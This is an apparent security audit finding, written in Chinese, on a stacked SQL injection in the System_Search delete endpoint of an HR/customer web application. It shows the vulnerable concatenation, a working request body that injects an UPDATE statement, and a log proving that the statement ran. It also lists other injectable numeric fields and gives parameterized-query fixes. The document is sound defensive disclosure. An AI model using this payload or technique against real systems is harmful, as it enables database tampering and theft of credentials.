# C-5 堆叠 SQL 注入（`System_Search` 数值上下文）

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 8.8 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) |
| **漏洞类型** | CWE-89 SQL 注入（堆叠查询） |
| **前置条件** | 持有**任意**已登录账号会话 |
| **影响** | 执行任意 SQL：读写任意表、篡改账号与客户数据、DROP/CREATE |
| **位置** | `src_HRTL_System/HRTL_System/System_Search.cs:72-79` |
| **PCAP** | `pcap/C5-stacked-sqli.pcapng`（1.7 KB） |
| **执行日志** | `pcap/C5-stacked-sqli.log` |
| **重放脚本** | `probe_C5.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 为什么 `DBstr` 拦不住

全站唯一的转义函数 `StrClass.DBstr()`（`StrClass.cs:355-374`）：

```csharp
public string DBstr(string str)
{
    str = str.Replace("\\", "/");
    str = str.Replace("'", "’");      // U+2019，非 ASCII 右单引号
    str = str.Replace("(", "（");      // 全角
    str = str.Replace(")", "）");      // 全角
    return str.Trim();
}
```

它把单引号替换成 `’`(U+2019)、圆括号替换成全角。SQLite 不把这些字符当语法记号（实测 `a = ’SECRET’` 报 `no such column`），因此**带引号和带括号的注入确实被堵死了**。

但它**完全没有处理"引号之外"的上下文**。当值被拼进**数值位置**时，攻击者不需要任何引号：

```csharp
string sql = "DELETE FROM [HR_System_Search] WHERE [ID]=" + sc.DBstr(ID);
//                                                       ^ 没有引号包裹
```

`ID = 1;UPDATE ...` 中 `;` 不是 `DBstr` 的替换目标，`UPDATE`/`SET`/`=` 也不需要引号 —— **堆叠注入成立**。

而 `DB.Add_Del_Update` 用的是 `Microsoft.Data.Sqlite`，默认**允许单条命令包含多条语句**，`ExecuteNonQuery` 会全部执行。

## 2. 漏洞代码

`System_Search.cs:72-79`：

```csharp
private async Task Set_Delete(string ID)
{
    string sql = "DELETE FROM [HR_System_Search] WHERE [ID]=" + sc.DBstr(ID);  // ID 来自 Data
    d.Add_Del_Update(sql);
    h_Cache.CacheFile_Set("P_GetAllSearch");
}
```

调用链：

```
POST /AJAX/Data.ashx
  FormName=System_Search              → Data.cs  switch  分发
  Command=Delete                      → System_Search.Start
  Data=1;UPDATE ...                   → Set_Delete(ID)  → 拼接 → ExecuteNonQuery
```

注意 `Data.cs:114` 会先 `Uri.UnescapeDataString`，然后 `Set_Delete(Data)` 收到的是**整段原始字符串**（不像其他分支会 `JsonToObj`）。

## 3. 利用与证据

为证明"语句确实执行"而非只是报错，用哨兵表：

```bash
# 建哨兵：audit_demo.x = 'BEFORE'
# 注入：     Data=1;UPDATE audit_demo SET x=31337
```

**PCAP 中该 POST 的请求体：**

```
FormName=System_Search, Command=Delete, Data=1;UPDATE audit_demo SET x=31337
```

**执行结果：**

```
[setup] 哨兵表 audit_demo.x = BEFORE
-- 注入前哨兵值 --
audit_demo = BEFORE
-- 发注入: Data=1;UPDATE audit_demo SET x=31337 --
-- 注入后哨兵值 (变了即证明语句执行) --
audit_demo = 31337          ← 语句已执行
-- 清理哨兵表 --
dropped
```

用 `1` 开头的目的是让前半句 `DELETE ... WHERE [ID]=1` 合法执行，从而不中断后续语句。

## 4. 同类注入点（同一 `DBstr` 抗性缺陷）

`DBstr` 的"引号+括号替换"对**所有数值上下文**都无效。代码库中同类（**[代码确认]**，未逐一发送）：

| 文件:行 | 形态 |
|---|---|
| `System_Search.cs:78` | `WHERE [ID]=` + `DBstr(ID)` — **本文，已验证堆叠** |
| `Client.cs:1066` | `AND [Share]=` + `DBstr(Search.Share)` — **布尔注入，见 H-2，已验证** |
| `Client_Aftermarket_Order.cs:1320,1354` | `WHERE [ID]=` + `DBstr(ID)` — 堆叠 |
| `Client_SendProduct_Order.cs:1267,1301` | `WHERE [ID]=` + `DBstr(ID)` — 堆叠 |
| `System_Product.cs:647,651` | `AND [Group] = ` / `AND [Activation] = ` + `DBstr(...)` |
| `System_Form.cs:447,452` | `COALESCE(CAST(... AS REAL),0) >= ` + `DBstr(数值搜索值)` — 客户端表单字段直接可控 |
| `Staff.cs:192,196,454,462` | `[WeiXin_Validation]=` / `[WeiXin_Remind]=` + `DBstr(...)`，未加引号 |

## 5. 危害

- 已登录用户可执行**任意 SQL**：改任意表、读任意表（含 `HR_Staff` 口令哈希、`HR_A_Cache` 会话）、`DROP TABLE`、`CREATE TABLE`；
- 与 **C-2**（LoginTo 提权）叠加 = 完整数据库控制；
- 因 `DBstr` 对 `;` 不处理，堆叠是**通用**能力，不限于本文这一处。

## 6. 修复

**根本修复 —— 全部参数化。** `DBstr` 不能承担任何安全职责：

```csharp
using var cmd = conn.CreateCommand();
cmd.CommandText = "DELETE FROM [HR_System_Search] WHERE [ID] = $id";
cmd.Parameters.AddWithValue("$id", int.Parse(ID));   // 数值强制类型
cmd.ExecuteNonQuery();
```

具体到本类问题：

1. **数值字段必须 `int.Parse` / `long.Parse`**，解析失败即拒绝，不进 SQL；
2. **禁止多语句**：`SqliteConnectionStringBuilder` 无直接开关，但参数化后即无堆叠可能；如需额外保险，可在执行前校验语句数量；
3. **标识符（表名/列名/ORDER BY）走白名单枚举**，不允许拼接（`Get_Statistics` 的 `tableName`/`colName`、`Get_ListPage` 的 `Order` 均属此列）；
4. `DBstr` 应**删除或降级为"仅用于日志展示"**，避免后来者误以为它是安全函数 —— 这是本次多个漏洞的共同根因；
5. 增加静态检查（如 CodeQL `cs/sql-injection`）防止回归。
